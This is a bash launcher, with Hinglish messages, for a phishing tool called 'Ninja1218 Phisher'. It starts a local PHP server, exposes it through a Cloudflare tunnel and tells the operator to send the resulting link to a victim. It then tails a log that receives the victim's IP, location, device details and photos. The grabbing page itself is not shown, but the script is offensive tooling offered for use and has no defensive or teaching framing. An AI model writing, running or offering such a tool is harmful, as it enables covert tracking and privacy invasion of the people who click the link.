#!/bin/bash
GREEN='\033[1;32m'; RED='\033[1;31m'; YELLOW='\033[1;33m'; BLUE='\033[1;34m'; NC='\033[0m'

trap ctrl_c INT
ctrl_c(){ echo -e "\n${RED}[*] Ninja Phisher band!${NC}"; pkill -f "php -S" 2>/dev/null; pkill cloudflared 2>/dev/null; exit 1; }

if ! command -v php &>/dev/null; then
  echo -e "${RED}[!] PHP install karo: pkg install php${NC}"; exit 1
fi
if ! command -v cloudflared &>/dev/null; then
  echo -e "${YELLOW}[*] Cloudflared install ho raha hai...${NC}"
  pkg install cloudflared -y
fi

mkdir -p photos
clear
echo -e "${BLUE}======================================${NC}"
echo -e "${BLUE}    N I N J A 1 2 1 8  P H I S H E R${NC}"
echo -e "${BLUE}======================================${NC}"
echo -e "${GREEN}[*] IP + LOCATION + DEVICE + PHOTO GRABBER${NC}\n"

php -S 127.0.0.1:8080 > /dev/null 2>&1 &
echo -e "${YELLOW}[*] Tunnel ban raha hai, 10 sec ruko...${NC}"

LINKFILE=$(mktemp)
cloudflared tunnel --url http://127.0.0.1:8080 > "$LINKFILE" 2>&1 &
sleep 10

LINK=$(grep -o "https://[a-z0-9-]*\.trycloudflare\.com" "$LINKFILE" | head -1)

if [ -z "$LINK" ]; then
  echo -e "${RED}[!] Tunnel fail! Internet check karo.${NC}"; ctrl_c
fi

echo -e "${GREEN}[*] YE LINK VICTIM KO BHEJO:${NC}"
echo -e "\033[1;35m$LINK\033[0m\n"
echo -e "${YELLOW}[*] Victim ka data yahi aayega (Ctrl+C = band):${NC}"
echo -e "${YELLOW}---------------------------------------${NC}"

touch log.txt
tail -f log.txt
